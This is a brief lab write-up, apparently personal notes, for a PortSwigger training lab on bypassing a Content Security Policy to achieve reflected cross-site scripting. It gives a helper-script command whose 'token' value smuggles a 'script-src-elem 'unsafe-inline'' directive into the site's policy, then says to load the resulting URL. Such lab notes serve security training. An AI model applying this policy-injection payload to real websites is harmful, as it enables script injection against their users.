# Reflected XSS protected by CSP, with CSP bypass

https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass

## Exploit

1. `python -m lib.xss.fire <lab-url> --context csp --base "token=;script-src-elem 'unsafe-inline'"`
2. Load the printed URL in the lab browser.
